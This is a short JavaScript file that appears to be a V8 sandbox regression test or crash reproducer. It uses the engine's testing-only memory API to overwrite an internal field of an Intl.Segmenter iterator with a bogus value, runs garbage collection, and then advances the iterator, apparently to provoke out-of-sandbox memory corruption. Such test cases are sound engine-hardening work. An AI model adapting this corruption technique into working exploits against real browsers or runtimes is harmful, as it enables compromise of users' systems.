const UNICODE_STRING_OFFSET = 20;

const segmenter = new Intl.Segmenter("en", { granularity: "word" });
const segments = segmenter.segment("aaa bar");
const iterator = segments[Symbol.iterator]();

const addr = Sandbox.getAddressOf(iterator);
const memory = new DataView(new Sandbox.MemoryView(0, 0x100000000));

memory.setUint32(addr + UNICODE_STRING_OFFSET, 0x1, true);

gc();

iterator.next();
